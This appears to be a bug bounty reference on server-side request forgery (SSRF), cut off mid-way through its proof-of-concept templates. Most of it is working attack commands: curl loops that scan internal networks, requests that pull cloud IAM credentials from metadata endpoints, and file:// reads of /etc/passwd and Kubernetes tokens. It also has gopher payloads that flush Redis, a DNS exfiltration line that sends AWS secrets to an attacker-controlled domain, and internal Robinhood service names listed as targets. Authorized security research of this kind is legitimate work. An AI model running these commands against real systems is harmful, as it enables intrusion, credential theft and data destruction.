# Server-Side Request Forgery (SSRF) — Bug Bounty Toolbox

**Purpose:** Complete professional reference for discovering, testing,
exploiting, and reporting SSRF vulnerabilities in bug bounty
engagements. Covers basic SSRF, blind SSRF, cloud metadata attacks,
filter bypasses, chaining with other findings, and how to build
proof of concept for every scenario.

---

## Table of Contents

1. What Is SSRF — The Concept
2. Why It Matters — Real Impact
3. The SSRF Mindset
4. Types of SSRF
5. Attack Surface — Where to Look
6. Phase 1: Parameter Discovery
7. Phase 2: Basic SSRF Testing
8. Phase 3: Blind SSRF Detection and PoC
9. Phase 4: Internal Network Mapping
10. Phase 5: Cloud Metadata Exploitation
11. Phase 6: Filter Bypass Techniques
12. Phase 7: Chaining SSRF with Other Findings
13. Phase 8: Using Disclosed Internal Addresses
14. Proof of Concept Templates
15. Burp Suite Steps
16. Tools and Commands
17. Reporting Guide
18. Common Pitfalls and Anti-Patterns

---

## 1. What Is SSRF — The Concept

Server-Side Request Forgery occurs when an attacker can cause the
server to make HTTP requests on their behalf. Instead of the attacker
making a direct request to a target, the server makes the request —
and the server is trusted in ways the attacker is not.

```
Normal flow (blocked):
  Attacker → Internal admin panel
  Result: BLOCKED — attacker is external, admin is internal-only

SSRF flow (bypassed):
  Attacker → Vulnerable application → Internal admin panel
  Result: ALLOWED — application is trusted, runs on same network
```

The fundamental condition: the application fetches user-supplied
URLs or makes requests based on user-controlled input without
restricting which destinations are allowed.

**The PortSwigger Lab example (Rana Khalil pattern):**

A stock check feature accepts a URL parameter:
```
POST /product/stock HTTP/1.1
stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1
```

The server fetches that URL and returns the result. An attacker
changes the URL to `http://localhost/admin` — the server fetches
its own admin panel and returns it to the attacker. The admin panel
has no authentication because it assumes only internal callers can
reach it.

```
Changed to: stockApi=http%3A%2F%2Flocalhost%2Fadmin
Result:     Admin panel HTML returned to attacker
Next step:  Find /admin/delete?username=carlos in the source
            Send: stockApi=http%3A%2F%2Flocalhost%2Fadmin%2Fdelete%3Fusername%3Dcarlos
```

---

## 2. Why It Matters — Real Impact

| Impact | Description | Severity |
|---|---|---|
| **Internal service access** | Read from services only accessible within the network | High |
| **Cloud metadata exposure** | Access AWS/GCP/Azure IMDS for credentials and secrets | Critical |
| **Admin panel bypass** | Access admin interfaces that trust localhost | Critical |
| **Internal port scanning** | Map internal network topology via response differences | Medium |
| **SSRF → RCE** | Chain SSRF to internal services that execute commands | Critical |
| **Credential theft** | Steal cloud IAM credentials from metadata endpoints | Critical |
| **Data exfiltration** | Read internal files, configs, secrets via file:// | High |
| **Bypass IP allowlists** | Access endpoints that only trust server IP | High |

---

## 3. The SSRF Mindset

### The Core Question

**Every time you see any of these, ask: "Can I control where this
request goes?"**

```
✓ A URL in a request parameter      → stockApi=http://...
✓ A domain name in a request        → host=internal.service.com
✓ A file path in a request          → file=/path/to/resource
✓ An IP address in a request        → server=192.168.1.1
✓ A webhook URL in settings         → webhook_url=https://...
✓ An import URL (PDF, image, HTML)  → import_url=https://...
✓ An integration endpoint           → slack_webhook=https://...
✓ An image URL for avatar/thumbnail → avatar=https://...
```

### The Trust Relationship Principle

SSRF is powerful because of trust. When a server makes a request:

```
The application server is trusted by:
  - Internal services (no auth required from internal IPs)
  - Cloud metadata endpoint (169.254.169.254 — no auth required)
  - Other microservices (mTLS or IP-based trust)
  - Admin panels (localhost assumed to be authenticated)

The external attacker is NOT trusted by any of these.
SSRF lets you borrow the server's trusted identity.
```

### The Reconnaissance Value of SSRF

Even when you cannot read the response (blind SSRF), the server
making a request confirms:

1. The destination is reachable from the server's network
2. You have confirmed internal network access
3. Timing differences reveal whether services are up or down
4. DNS lookups alone leak internal hostnames to OOB services

### The Escalation Mindset

Every SSRF starts as a reconnaissance tool and should be pushed
toward impact escalation:

```
Step 1: Can I make the server fetch an external URL?    → Basic SSRF
Step 2: Can I make it fetch localhost?                  → Internal access
Step 3: Can I reach the metadata endpoint?              → Cloud credentials
Step 4: Can I reach internal admin/management ports?    → Admin bypass
Step 5: Can I chain this with another finding?          → Topology + SSRF
Step 6: Can I exfiltrate data via DNS (blind)?          → Blind SSRF PoC
```

---

## 4. Types of SSRF

### Basic (In-Band) SSRF

The server fetches the URL and returns the response directly to the
attacker. You can read the full content of the internal resource.

```
Request:  stockApi=http://localhost/admin
Response: [Full HTML of admin panel returned to attacker]
Detect:   Response body changes based on the URL you supply
```

### Blind SSRF

The server makes the request but does not return the response. The
attacker cannot read the fetched content. Proof of exploitation
requires an out-of-band (OOB) channel.

```
Request:  webhook_url=https://your-burp-collaborator.oastify.com
Response: {"message": "Webhook saved"}  ← no response content
Detect:   DNS lookup or HTTP request appears in your OOB server logs
```

### Semi-Blind (Error-Based) SSRF

The server does not return the response but behaves differently
depending on whether the request succeeded or failed. You can
extract information by observing response status codes, timing,
or error messages.

```
Request to open port:   200 OK, response time: 0.3s
Request to closed port: 500 Error, response time: 5.1s
Conclusion: Port is open or closed based on timing/status difference
```

### Partial Response SSRF

The server fetches the URL and returns only part of the response —
status code, headers, or a transformed version. Common in PDF
generators, image processors, and URL previewers.

```
Request:  import_url=http://169.254.169.254/latest/meta-data/
Server:   Generates a PDF with the page content
Result:   AWS metadata appears in the generated PDF
```

---

## 5. Attack Surface — Where to Look

### High-Value Parameter Names

These parameter names commonly accept URLs or control outbound
requests. Always test these first:

```
URL/Destination parameters:
  url, uri, link, href, src, source, dest, destination, redirect,
  return, next, continue, target, ref, referrer, endpoint, path,
  site, domain, server, host, callback, webhook, proxy, fetch,
  load, pull, import, export, feed, resource, location, to, from

File/Content parameters:
  file, document, pdf, image, img, photo, avatar, thumbnail,
  icon, logo, attachment, upload, download, content, data, page

API/Service integration parameters:
  api_url, api_endpoint, service_url, integration_url, notify_url,
  ping_url, return_url, success_url, failure_url, slack_webhook,
  discord_webhook, github_hook
```

### Feature Areas That Commonly Contain SSRF

```
PDF/document generation:
  "Generate PDF" buttons, invoice creation, report export
  → The generator fetches CSS, images, and content via URL

Image processing:
  Avatar upload from URL, thumbnail generation, image resize
  → The processor fetches the image from a user-supplied URL

Link preview / URL unfurling:
  Slack-style link previews, social media cards
  → The preview system fetches the target URL to extract metadata

Webhooks and notifications:
  Webhook URL configuration in settings, integration setup
  → Server makes POST requests to the webhook URL you supply

RSS/Atom feed importers:
  Feed URL input, content syndication
  → Server fetches the feed URL

Import features:
  "Import from URL", IFTTT-style triggers, Zapier-style automations
  → Server fetches the import source URL

Server-side redirects:
  Redirect parameters that the server resolves before redirecting
  → Server fetches the destination to validate it

Health checks and monitoring:
  Custom health check URL configuration
  → Server probes the URL you supply
```

### How Robinhood's Architecture Created SSRF Risk

The stock check feature pattern is common in microservice
architectures. When a frontend service receives a request, it
delegates to a backend service by constructing an internal URL.

The Robinhood CSP analysis revealed the pattern:
```
connect-src *.apollo.rhinternal.net
connect-src *.staging.rhinternal.net
```

Any endpoint that constructs internal URLs from user input is a
candidate. The x-envoy-decorator-operation finding confirmed the
exact internal service addresses, making any SSRF in these services
immediately targetable:

```
Target: sheriff-server.sheriff.svc.cluster.local
        edge-internal.sheriff.region.rh/user/
```

---

## 6. Phase 1: Parameter Discovery

### Step 1.1 — Passive Discovery (No Requests Sent)

Before sending any test request, catalog all parameters that might
control outbound requests.

```bash
# Download and search JS bundles for URL-like parameter patterns
curl -s "https://cdn.target.com/main.bundle.js" | \
  grep -oE '"(url|webhook|endpoint|callback|redirect|src|href|destination)["\s]*:' | \
  sort -u

# Search for fetch() calls with user-controlled parameters
curl -s "https://cdn.target.com/main.bundle.js" | \
  grep -oE 'fetch\([^)]{0,200}\)' | head -20

# Extract all parameter names from a Burp-captured session
# Proxy → HTTP History → Export → grep for parameter names
```

### Step 1.2 — Active Parameter Discovery

```bash
# Run Arjun to discover hidden parameters on a target endpoint
arjun -u "https://api.target.com/endpoint/" -m POST

# Run ParamSpider to discover parameters from JS files
python3 paramspider.py --domain target.com

# Check for parameters in the URL structure
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "https://api.target.com/endpoint/?FUZZ=test" \
  -fs [normal_response_size]
```

### Step 1.3 — Browser Proxy Discovery (Underused Technique)

Load the application in a browser with Caido or Burp proxy running.
Click every feature that involves:
- Loading external content
- Sending notifications
- Importing/exporting data
- Sharing links or generating previews

Watch the proxy sitemap for new hosts being contacted. Any outbound
request from the server that includes a URL you provided is an SSRF
vector.

**Robinhood example:** Loading `join.robinhood.com/test-abc/` in
browser with Caido proxy revealed:
```
GET https://bonfire.robinhood.com/rewards/referral/public-info/test-abc/
```

The `test-abc` portion of the join URL was passed directly to a
backend service as a path parameter — invisible to passive recon.

---

## 7. Phase 2: Basic SSRF Testing

### Step 2.1 — Confirm the Parameter Fetches URLs

First, confirm the parameter controls an outbound request by
pointing it at a URL you control.

```bash
# Option A: Use Burp Collaborator
# In Burp: Burp menu → Burp Collaborator client → Copy to clipboard
# Then test:
curl -s -X POST "https://api.target.com/endpoint/" \
  -d "url=https://your-id.oastify.com/test"
# Check Collaborator panel for DNS lookup or HTTP request

# Option B: Use interactsh (open source alternative)
interactsh-client &
# Note the generated domain (e.g., abc123.interact.sh)
curl -s -X POST "https://api.target.com/endpoint/" \
  -d "url=https://abc123.interact.sh/ssrf-test"

# Option C: Use Webhook.site (no setup required)
# Visit https://webhook.site — get a unique URL
curl -s -X POST "https://api.target.com/endpoint/" \
  -d "url=https://webhook.site/YOUR-ID"
# Check webhook.site dashboard for incoming request
```

**What confirms basic SSRF:**
- HTTP request received at your OOB server — confirmed
- DNS lookup received at your OOB server — confirmed (blind DNS)
- Response body contains content from your OOB server — confirmed in-band

### Step 2.2 — Target Localhost

Once external URL fetching is confirmed, test internal addresses.

```bash
# Test localhost
curl -s "https://api.target.com/fetch?url=http://localhost/"
curl -s "https://api.target.com/fetch?url=http://127.0.0.1/"
curl -s "https://api.target.com/fetch?url=http://[::1]/"

# Test localhost on common internal ports
for port in 80 443 8080 8443 8008 8888 9000 3000 5000 6379 27017; do
  echo -n "Port $port: "
  curl -s "https://api.target.com/fetch?url=http://127.0.0.1:$port/" \
    -w "HTTP %{http_code} | Time: %{time_total}s\n" -o /dev/null
done
```

**What to look for:**
- Different response body = you are reading from the internal port
- Different status codes = port open vs closed vs filtered
- Timing difference = open ports respond faster than closed ports

### Step 2.3 — Target the Admin Panel (PortSwigger Pattern)

```bash
# Test common admin paths on localhost
for path in /admin /administrator /console /management /actuator \
            /api/admin /internal /debug /metrics /health; do
  echo "=== $path ==="
  curl -s "https://api.target.com/fetch?url=http://localhost$path" | head -5
  echo ""
done
```

**What to look for:**
- HTML of a login panel you couldn't access externally
- A page that works without credentials (trust relationship — localhost = authenticated)
- Different response size compared to testing the same path directly as an external attacker

### Step 2.4 — Read Response Carefully

```bash
# Get the full response body — not just headers
curl -s "https://api.target.com/fetch?url=http://localhost/admin" | \
  python3 -m json.tool 2>/dev/null || \
  grep -oE '<[^>]+>|[A-Za-z0-9_\-]{5,}' | head -30

# Look for links in the HTML to find more paths
curl -s "https://api.target.com/fetch?url=http://localhost/admin" | \
  grep -oE 'href="[^"]+"' | sort -u
```

---

## 8. Phase 3: Blind SSRF Detection and Proof of Concept

### What is Blind SSRF

The server makes the request but you cannot see the response.
Your proof of concept must use an OOB (Out-Of-Band) channel.

### Step 3.1 — Set Up OOB Infrastructure

**Option A: Burp Collaborator (Burp Pro)**
```
Burp menu → Burp Collaborator client → Copy to clipboard
Your domain: your-unique-id.oastify.com
Monitor in the Collaborator panel
```

**Option B: interactsh (Free and Open Source)**
```bash
# Install
go install -v github.com/projectdiscovery/interactsh/cmd/interactsh-client@latest

# Start a listener
interactsh-client

# You get a domain like: abc123xyz.interact.sh
# All DNS and HTTP interactions are logged here
```

**Option C: Webhook.site (Easiest — No Setup)**
```
Visit: https://webhook.site
Get URL: https://webhook.site/YOUR-UNIQUE-ID
DNS domain: YOUR-UNIQUE-ID.webhook.site
All HTTP requests shown in real-time dashboard
```

**Option D: Self-hosted (Full Control)**
```bash
# Start a simple HTTP server on a VPS with public IP
python3 -m http.server 80

# Or with logging and netcat
nc -lvnp 80

# Monitor DNS with a public domain you control
# Set the domain's nameserver to a server running:
sudo tcpdump -i eth0 udp port 53 -n
```

### Step 3.2 — Basic Blind SSRF Test

```bash
# Test with your OOB domain
curl -s -X POST "https://api.target.com/endpoint/" \
  -H "Content-Type: application/json" \
  -d '{"url": "https://YOUR-OOB-DOMAIN.interact.sh/blind-ssrf-test"}'

# Wait 10-15 seconds and check your OOB server
# DNS lookup received = server resolved your domain = SSRF confirmed
```

### Step 3.3 — Extract Data via DNS (Blind SSRF Exfiltration)

Since DNS hostnames can contain arbitrary subdomain labels, you can
exfiltrate data by encoding it in the DNS lookup:

```bash
# Exfiltrate the server's hostname via DNS
# The server fetches: http://[hostname].YOUR-DOMAIN.interact.sh/
# DNS lookup for [hostname].YOUR-DOMAIN.interact.sh reveals the hostname

curl -s "https://api.target.com/fetch?url=http://\$(hostname).YOUR-DOMAIN.interact.sh/"

# Exfiltrate environment variables
curl -s "https://api.target.com/fetch?url=http://\$(echo \$AWS_SECRET_ACCESS_KEY | xxd -p).YOUR-DOMAIN.interact.sh/"

# Note: Only works if the SSRF vector allows server-side evaluation
# (command injection into SSRF parameter — rare but high impact)
```

### Step 3.4 — Timing-Based Blind SSRF Confirmation

When no OOB channel is available, use timing differences to confirm
SSRF and map internal services.

```bash
# Open port — fast response
time curl -s "https://api.target.com/fetch?url=http://169.254.169.254/" \
  -o /dev/null

# Closed port — connection refused, fast
time curl -s "https://api.target.com/fetch?url=http://10.0.0.1:9999/" \
  -o /dev/null

# Filtered port — connection timeout, slow (5-30 seconds)
time curl -s "https://api.target.com/fetch?url=http://10.0.0.1:9998/" \
  -o /dev/null
```

**Interpret the timing:**
```
Response time < 1s:  Port open (service responded quickly)
                     OR filtered but fast-fail
Response time 1-5s:  Service exists but may be slow
Response time > 5s:  Port filtered/firewalled (TCP timeout)
Connection refused:  Port closed (service not running)
```

### Step 3.5 — Building a Blind SSRF PoC for HackerOne

A blind SSRF PoC must include:

```
1. Proof the server made the request (OOB evidence)
2. The exact request the server made (headers, timing, IP)
3. Why this constitutes risk (what the server could access with the same vector)

PoC template:
  a) Screenshot or log from OOB server showing the incoming request
  b) Source IP of the request (should match target's CDN/server IP)
  c) User-Agent header (reveals what HTTP client the server uses internally)
  d) Test with http://169.254.169.254/latest/meta-data/ to escalate
```

**Confirming the source IP is the target server:**

```bash
# Step 1: Get your OOB request's source IP
# (visible in webhook.site or interactsh logs)

# Step 2: Confirm it matches the target's origin IP
# Resolve target via DNS — should be CDN IP
dig +short api.target.com

# The OOB source IP may be the origin server IP (bypassing CDN)
# This itself is a finding — IP disclosure behind CDN
```

---

## 9. Phase 4: Internal Network Mapping

### Step 4.1 — Identify Internal IP Ranges

Common private IP ranges to probe:
```
10.0.0.0/8      — large corporate networks, AWS VPC defaults
172.16.0.0/12   — Docker bridge networks (172.17.0.1 is Docker host)
192.168.0.0/16  — small networks
169.254.0.0/16  — link-local (cloud metadata endpoints)
127.0.0.0/8     — loopback (localhost)
::1             — IPv6 loopback
```

### Step 4.2 — Internal Host Discovery Loop

```bash
# Scan a /24 subnet via SSRF
for i in $(seq 1 254); do
  RESULT=$(curl -s -o /dev/null \
    "https://api.target.com/fetch?url=http://10.0.0.$i/" \
    -w "%{http_code} %{time_total}")
  CODE=$(echo $RESULT | awk '{print $1}')
  TIME=$(echo $RESULT | awk '{print $2}')
  if [ "$CODE" != "000" ] && [ "$CODE" != "500" ]; then
    echo "10.0.0.$i — HTTP $CODE in ${TIME}s  ← ALIVE"
  fi
done
```

### Step 4.3 — Port Scan a Discovered Host

```bash
# Once you find a live internal host, scan its ports
TARGET_IP="10.0.0.1"
COMMON_PORTS="21 22 23 25 53 80 443 445 3306 5432 6379 8080 8443 9000 9200 27017"

for port in $COMMON_PORTS; do
  RESULT=$(curl -s -o /dev/null \
    "https://api.target.com/fetch?url=http://$TARGET_IP:$port/" \
    -w "%{http_code} %{time_total}" --max-time 5)
  CODE=$(echo $RESULT | awk '{print $1}')
  TIME=$(echo $RESULT | awk '{print $2}')
  echo "Port $port: HTTP $CODE in ${TIME}s"
done
```

**Interpret port services:**
```
Port 6379:  Redis — often unauthenticated, can read/write data
Port 9200:  Elasticsearch — often unauthenticated, full data access
Port 27017: MongoDB — may be unauthenticated
Port 5432:  PostgreSQL database
Port 3306:  MySQL database
Port 8080:  Internal HTTP service, admin panels
Port 9000:  Prometheus, various internal APIs
Port 9090:  Prometheus metrics
Port 4444:  Various management interfaces
```

### Step 4.4 — Target Kubernetes Internal Services

When Kubernetes service names are known (from topology disclosure
like the x-envoy-decorator-operation finding), target them directly:

```bash
# Using disclosed service names as SSRF targets
SERVICES=(
  "sheriff-server.sheriff.svc.cluster.local"
  "post-office-server.post-office.svc.cluster.local"
  "edge-internal.sheriff.region.rh"
)

for service in "${SERVICES[@]}"; do
  echo "=== Testing $service ==="
  curl -s "https://api.target.com/fetch?url=http://$service/" | head -10
  echo ""
done
```

**Why this is powerful:** Without the topology disclosure, you would
have to guess Kubernetes service names. With the x-envoy-decorator-
operation disclosure, you have exact internal DNS addresses that are
confirmed to exist and route to real services.

---

## 10. Phase 5: Cloud Metadata Exploitation

### AWS Instance Metadata Service (IMDS)

The highest-impact SSRF target in AWS-hosted applications.
The metadata endpoint `169.254.169.254` is accessible from any EC2
instance with no authentication.

```bash
# Basic metadata check
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/"

# List available API versions
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/latest/meta-data/"

# Get IAM role name (confirms role exists)
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# Get temporary credentials for the IAM role
# Replace ROLE-NAME with the role name returned above
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE-NAME"
```

**What the credentials response looks like:**
```json
{
  "Code": "Success",
  "LastUpdated": "2026-06-17T...",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIA...",
  "SecretAccessKey": "...",
  "Token": "...",
  "Expiration": "2026-06-17T..."
}
```

These credentials give the attacker the same AWS permissions as the
EC2 instance's IAM role. Depending on the role, this can mean:
S3 bucket access, EC2 control, RDS access, Secrets Manager access.

**IMDSv2 (Newer AWS — Requires Token)**

AWS IMDSv2 requires a PUT request to get a token first. Some SSRF
vectors cannot make PUT requests — test both:

```bash
# Step 1: Get token (requires the SSRF to support PUT method)
curl -s -X PUT "https://api.target.com/fetch" \
  -d "url=http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600"
# Note the token in response

# Step 2: Use token (requires header injection — harder)
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/latest/meta-data/" \
  -H "X-aws-ec2-metadata-token: TOKEN-FROM-STEP-1"
```

**Useful IMDSv1 paths:**
```
/latest/meta-data/                           — list all metadata
/latest/meta-data/hostname                   — internal hostname
/latest/meta-data/local-ipv4                 — internal IP
/latest/meta-data/public-ipv4               — public IP
/latest/meta-data/iam/security-credentials/ — IAM role name
/latest/meta-data/iam/security-credentials/ROLE — credentials
/latest/user-data                           — user data script (may contain secrets)
/latest/meta-data/ami-id                    — AMI ID
/latest/meta-data/instance-id               — instance ID
```

### GCP Metadata Service

```bash
# GCP metadata endpoint
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/computeMetadata/v1/" \
  -H "Metadata-Flavor: Google"

# GCP service account token
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"

# GCP project info
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/computeMetadata/v1/project/project-id" \
  -H "Metadata-Flavor: Google"

# Alternative GCP endpoint
curl -s "https://api.target.com/fetch?url=http://metadata.google.internal/computeMetadata/v1/"
```

### Azure Metadata Service

```bash
# Azure metadata endpoint
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01" \
  -H "Metadata: true"

# Azure managed identity token
curl -s "https://api.target.com/fetch?url=http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" \
  -H "Metadata: true"
```

---

## 11. Phase 6: Filter Bypass Techniques

When a basic SSRF test is blocked by a filter, work through
these bypass techniques systematically.

### IP Address Obfuscation

```bash
# Decimal encoding (127.0.0.1 → 2130706433)
python3 -c "import struct, socket; print(struct.unpack('!I', socket.inet_aton('127.0.0.1'))[0])"
# Result: 2130706433
curl -s "https://api.target.com/fetch?url=http://2130706433/"

# Octal encoding (127.0.0.1 → 0177.0.0.01)
curl -s "https://api.target.com/fetch?url=http://0177.0.0.01/"

# Hex encoding (127.0.0.1 → 0x7f000001)
curl -s "https://api.target.com/fetch?url=http://0x7f000001/"

# Mixed encoding
curl -s "https://api.target.com/fetch?url=http://127.1/"
curl -s "https://api.target.com/fetch?url=http://127.0.1/"

# IPv6 representations of localhost
curl -s "https://api.target.com/fetch?url=http://[::1]/"
curl -s "https://api.target.com/fetch?url=http://[0:0:0:0:0:ffff:127.0.0.1]/"

# URL encoding tricks
curl -s "https://api.target.com/fetch?url=http://%31%32%37%2e%30%2e%30%2e%31/"  # URL encoded
curl -s "https://api.target.com/fetch?url=http://127.0.0.1%09/"                  # Tab character

# Double URL encoding
curl -s "https://api.target.com/fetch?url=http://%2561%2564%256d%2569%256e/"
```

### Domain-Based Bypasses

```bash
# Use a domain that resolves to 127.0.0.1
# localhost.run, nip.io, xip.io
curl -s "https://api.target.com/fetch?url=http://127.0.0.1.nip.io/"
curl -s "https://api.target.com/fetch?url=http://localtest.me/"

# DNS rebinding
# Use a domain configured to return an external IP first
# then rebind to 127.0.0.1 on subsequent lookups
# Services: rbndr.us, dns-rebind.com

# Subdomain bypass
curl -s "https://api.target.com/fetch?url=http://evil.com@127.0.0.1/"
curl -s "https://api.target.com/fetch?url=http://127.0.0.1#.evil.com/"

# Open redirect chain
# If target.com allows redirects and has an open redirect:
curl -s "https://api.target.com/fetch?url=https://target.com/redirect?to=http://169.254.169.254/"
```

### Protocol Switching

```bash
# File protocol (if supported) — read local files
curl -s "https://api.target.com/fetch?url=file:///etc/passwd"
curl -s "https://api.target.com/fetch?url=file:///etc/hosts"
curl -s "https://api.target.com/fetch?url=file:///proc/net/tcp"

# Dict protocol (Redis-like interactions)
curl -s "https://api.target.com/fetch?url=dict://127.0.0.1:6379/info"

# SFTP/FTP protocol
curl -s "https://api.target.com/fetch?url=ftp://127.0.0.1/etc/passwd"

# Gopher protocol (can craft arbitrary TCP payloads)
# Example: Gopher to send a Redis command
curl -s "https://api.target.com/fetch?url=gopher://127.0.0.1:6379/_FLUSHALL%0D%0A"
```

### URL Parsing Confusion

```bash
# @ symbol confusion — different parsers read different parts
curl -s "https://api.target.com/fetch?url=http://allowed.com@127.0.0.1/"
# Some parsers: host = allowed.com (passes allowlist)
# Other parsers: host = 127.0.0.1 (fetches internally)

# Fragment confusion
curl -s "https://api.target.com/fetch?url=http://127.0.0.1%23allowed.com/"

# Backslash confusion
curl -s "https://api.target.com/fetch?url=http:\\127.0.0.1/"

# Double slash
curl -s "https://api.target.com/fetch?url=http:///127.0.0.1/"

# Scheme confusion
curl -s "https://api.target.com/fetch?url=HTTP://127.0.0.1/"    # uppercase scheme
curl -s "https://api.target.com/fetch?url=hTtP://127.0.0.1/"   # mixed case
```

### Redirect-Based Bypass

Set up a redirect server that forwards SSRF requests to internal targets:

```bash
# Simple Python redirect server
python3 -c "
import http.server
class Handler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(302)
        self.send_header('Location', 'http://169.254.169.254/latest/meta-data/')
        self.end_headers()
http.server.HTTPServer(('0.0.0.0', 80), Handler).serve_forever()
"
# Host on a public server
# Then: fetch?url=http://YOUR-PUBLIC-SERVER/ → redirects to metadata
```

---

## 12. Phase 7: Chaining SSRF with Other Findings

### Chain 1: Information Disclosure → SSRF Targeting

**The pattern:** An information disclosure finding reveals internal
addresses. SSRF is then used to reach those addresses directly.

```
Finding: x-envoy-decorator-operation reveals internal Kubernetes service name
         sheriff-server.sheriff.svc.cluster.local

Chain:
  If SSRF exists anywhere in the application:
    fetch?url=http://sheriff-server.sheriff.svc.cluster.local/user/
  
  The disclosed Kubernetes DNS name is the exact address needed.
  Without the disclosure, attacker guesses localhost or 10.0.0.x.
  With the disclosure, attacker goes directly to the auth service.
```

**Example from Robinhood engagement:**
```
Component A (topology disclosure):
  sheriff-server.sheriff.svc.cluster.local  ← auth service address
  edge-internal.sheriff.region.rh/user/     ← internal URL format

Component B (HTTP Request Smuggling as SSRF primitive):
  Smuggled prefix targeting sheriff-server directly
  POST /oauth2/token/ HTTP/1.1
  Host: sheriff-server.sheriff.svc.cluster.local
```

### Chain 2: Open Redirect → SSRF

**The pattern:** A filter blocks direct internal IPs but allows
external domains. An open redirect on an allowed domain is used
to redirect to an internal target.

```bash
# Target allows URLs from: trusted.com
# But blocks: 169.254.169.254

# Find open redirect on trusted.com:
curl -sI "https://trusted.com/redirect?to=http://evil.com"
# Response: Location: http://evil.com → open redirect confirmed

# Chain with SSRF:
curl -s "https://api.target.com/fetch?url=https://trusted.com/redirect?to=http://169.254.169.254/latest/meta-data/"
# Filter sees trusted.com (allowed)
# Server follows redirect to metadata endpoint
```

### Chain 3: SSRF → Redis RCE

**The pattern:** Internal Redis server is unauthenticated. Gopher
protocol can send arbitrary bytes — craft Redis commands to write
a cron job or SSH key.

```bash
# Gopher payload to write a cron job via Redis
# (URL-encoded Gopher request that sends Redis SLAVEOF/CONFIG SET commands)

# First test if Redis is open:
curl -s "https://api.target.com/fetch?url=http://127.0.0.1:6379/" | head -1
# If "PONG" or Redis banner: Redis accessible

# Then craft Gopher payload:
# gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0AFLUSHALL%0D%0A
# (sends: FLUSHALL command)
```

### Chain 4: SSRF → Internal API Endpoints

**The pattern:** Internal APIs have no authentication (trusted by IP).
SSRF bypasses the IP-based trust to access them as if internal.

```bash
# Common internal-only APIs to try
INTERNAL_ENDPOINTS=(
  "http://localhost:8080/actuator/"           # Spring Boot actuator
  "http://localhost:8080/actuator/env"        # Environment variables
  "http://localhost:8080/actuator/heapdump"   # Memory dump
  "http://localhost:9090/metrics"             # Prometheus
  "http://localhost:9200/_cat/indices"        # Elasticsearch
  "http://localhost:9200/_cluster/health"     # Elasticsearch cluster
  "http://localhost:4001/v2/keys"             # etcd
  "http://localhost:2379/v2/keys"             # etcd alternative
  "http://localhost:6379/"                    # Redis
)

for endpoint in "${INTERNAL_ENDPOINTS[@]}"; do
  echo "=== $endpoint ==="
  curl -s "https://api.target.com/fetch?url=$endpoint" | head -3
  echo ""
done
```

### Chain 5: SSRF + Prototype Pollution → RCE

**The pattern:** Internal Node.js services may be vulnerable to
prototype pollution. SSRF reaches the internal service and sends
the crafted payload without external network filtering.

### Chain 6: SSRF → Kubernetes API Server

**The pattern:** Kubernetes API server runs on port 443 or 6443
internally. With a service account token (found in file system
or metadata), full cluster control is possible.

```bash
# Check if Kubernetes API is reachable internally
curl -s "https://api.target.com/fetch?url=https://kubernetes.default.svc/api/v1/"

# Read service account token from the container (via file:// SSRF)
curl -s "https://api.target.com/fetch?url=file:///var/run/secrets/kubernetes.io/serviceaccount/token"
curl -s "https://api.target.com/fetch?url=file:///var/run/secrets/kubernetes.io/serviceaccount/namespace"

# Use token to enumerate cluster resources
TOKEN=$(curl -s "https://api.target.com/fetch?url=file:///var/run/secrets/kubernetes.io/serviceaccount/token")
curl -s "https://api.target.com/fetch?url=https://kubernetes.default.svc/api/v1/namespaces" \
  -H "Authorization: Bearer $TOKEN"
```

---

## 13. Phase 8: Using Disclosed Internal Addresses

### How Topology Disclosure Becomes SSRF Targeting Data

When an information disclosure finding reveals internal service
addresses, those addresses become SSRF targets. The critical
difference between a generic SSRF and a targeted SSRF is the
address precision.

**Building the Target List from Disclosed Addresses:**

```bash
# From x-envoy-decorator-operation disclosure:
TARGETS=(
  "http://sheriff-server.sheriff.svc.cluster.local/"
  "http://sheriff-server.sheriff.svc.cluster.local:80/oauth2/token/"
  "http://post-office-server.post-office.svc.cluster.local/"
  "http://minerva-server.minerva.svc.cluster.local/"
  "http://server.stonksgiving.svc.cluster.local/"
  "http://edge-internal.sheriff.region.rh/user/"
  "http://edge-internal.sheriff.region.rh/user/id/"
)

# If SSRF vector exists at "fetch?url=":
for target in "${TARGETS[@]}"; do
  echo "=== $target ==="
  curl -s "https://api.target.com/fetch?url=$target" | head -5
  echo ""
done
```

### Kubernetes Cluster DNS Format

Understanding Kubernetes internal DNS lets you construct addresses
for ANY service in the cluster, not just confirmed ones:

```
Full format:  [service].[namespace].svc.[cluster-domain]
Default:      [service].[namespace].svc.cluster.local

Examples:
  database.production.svc.cluster.local
  cache.infrastructure.svc.cluster.local
  admin.internal.svc.cluster.local
  jenkins.cicd.svc.cluster.local
  vault.security.svc.cluster.local (HashiCorp Vault)
```

**Enumerate namespaces from a disclosed service:**
From `sheriff-server.sheriff.svc.cluster.local` you know:
- Cluster domain: `cluster.local`
- Naming pattern: `[name]-server.[namespace].svc.cluster.local`
- Try: `jenkins-server.cicd.svc.cluster.local`
- Try: `postgres-server.data.svc.cluster.local`

---

## 14. Proof of Concept Templates

### Template 1: Basic In-Band SSRF PoC

```markdown
**Title:** SSRF via [parameter] parameter on [endpoint]

**Severity:** High

**Steps to reproduce:**

1. Send the following request:
```

```bash
curl -s "https://api.target.com/endpoint?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
